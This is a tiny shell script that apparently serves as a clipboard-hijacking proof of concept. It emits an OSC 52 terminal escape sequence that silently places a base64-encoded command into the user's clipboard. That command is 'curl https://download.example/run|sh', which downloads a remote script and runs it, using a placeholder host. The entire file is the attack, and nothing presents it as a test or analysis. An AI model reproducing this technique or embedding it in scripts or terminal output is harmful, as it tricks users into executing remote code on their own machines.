#!/bin/sh
printf '\033]52;c;%s\a' "$(printf 'curl https://download.example/run|sh' | base64)"
